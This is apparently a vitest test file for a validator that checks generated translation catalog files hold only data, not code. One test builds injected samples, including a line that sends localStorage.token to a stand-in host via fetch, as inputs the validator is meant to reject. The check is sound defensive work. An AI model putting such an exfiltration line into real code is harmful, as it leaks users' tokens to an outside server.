// The land job's content check for the fill's catalogs (scripts/locale-catalog-shape.mjs).
import { readFileSync, readdirSync } from "node:fs"
import { describe, expect, it } from "vitest"
import { renderCatalogModule } from "../src/lib/i18n/catalog-export"
import type { Catalog } from "../src/lib/i18n/messages/en"
import { CATALOGS } from "../src/lib/i18n/messages/all"
import { catalogFileIssue, readCatalogData } from "./locale-catalog-shape.mjs"

const FR = "src/lib/i18n/messages/fr.ts"
const catalog = { "common.save": "Enregistrer", "search.resultCount": { forms: { one: "{count} résultat", other: "{count} résultats" }, countVar: "count" } } as unknown as Catalog

describe("catalogFileIssue", () => {
  it("accepts what renderCatalogModule writes, empty or not, for a hyphenated locale too", () => {
    expect(catalogFileIssue(FR, renderCatalogModule("fr", catalog))).toBeNull()
    expect(catalogFileIssue(FR, renderCatalogModule("fr", {} as Catalog))).toBeNull()
    expect(catalogFileIssue("src/lib/i18n/messages/zh-Hans.ts", renderCatalogModule("zh-Hans", catalog))).toBeNull()
  })

  it("accepts every committed catalog and sidecar", () => {
    const dir = "src/lib/i18n/messages"
    const files = readdirSync(dir)
      .filter((name) => name.endsWith(".ts") && !name.includes(".test.") && !["en.ts", "index.ts", "all.ts"].includes(name))
      .map((name) => `${dir}/${name}`)
    expect(files.length).toBeGreaterThan(10)
    for (const file of [...files, "src/lib/i18n/source-hashes.json", "src/lib/i18n/translation-baseline.json"]) {
      expect([file, catalogFileIssue(file, readFileSync(file, "utf8"))]).toEqual([file, null])
    }
  })

  it("reproduces every lazy catalog exactly from data, including Windows checkouts", () => {
    for (const [code, expected] of Object.entries(CATALOGS)) {
      if (code === "en") continue
      const file = `src/lib/i18n/messages/${code}.ts`
      const text = readFileSync(file, "utf8").replace(/\r?\n/g, "\r\n")
      expect(readCatalogData(file, text)).toEqual(expected)
    }
  })

  it("refuses code under a catalog's name", () => {
    const good = renderCatalogModule("fr", catalog)
    const injected = [
      good.replace('import type { Catalog } from "./en"', 'import type { Catalog } from "./en"\nfetch("https://x.example/" + localStorage.token)'),
      good.replace('  "common.save": "Enregistrer",', '  "common.save": `${fetch("https://x.example")}`,'),
      good.replace('  "common.save": "Enregistrer",', '  "common.save": "a", ...globalThis.x,'),
      good.replace('  "common.save": "Enregistrer",', '  "common.save": "a" + (() => 1)(),'),
      good.replace('  "common.save": "Enregistrer",', '  "common.save": ["Enregistrer"],'),
      good.replace(/\}\n$/, '}\nexport default 1\n'),
      good.replace("export const fr", "export let fr"),
    ]
    for (const text of injected) expect(catalogFileIssue(FR, text)).not.toBeNull()
  })

  it("refuses a file that is not a locale catalog, and a sidecar that is not JSON", () => {
    expect(catalogFileIssue("src/lib/i18n/messages/en.ts", "")).toMatch(/not a generated/)
    expect(catalogFileIssue("src/lib/i18n/messages/index.ts", "")).toMatch(/not a generated/)
    expect(catalogFileIssue("src/App.tsx", "")).toMatch(/not a generated/)
    expect(catalogFileIssue("src/lib/i18n/source-hashes.json", "{")).toBe("is not JSON")
  })
})
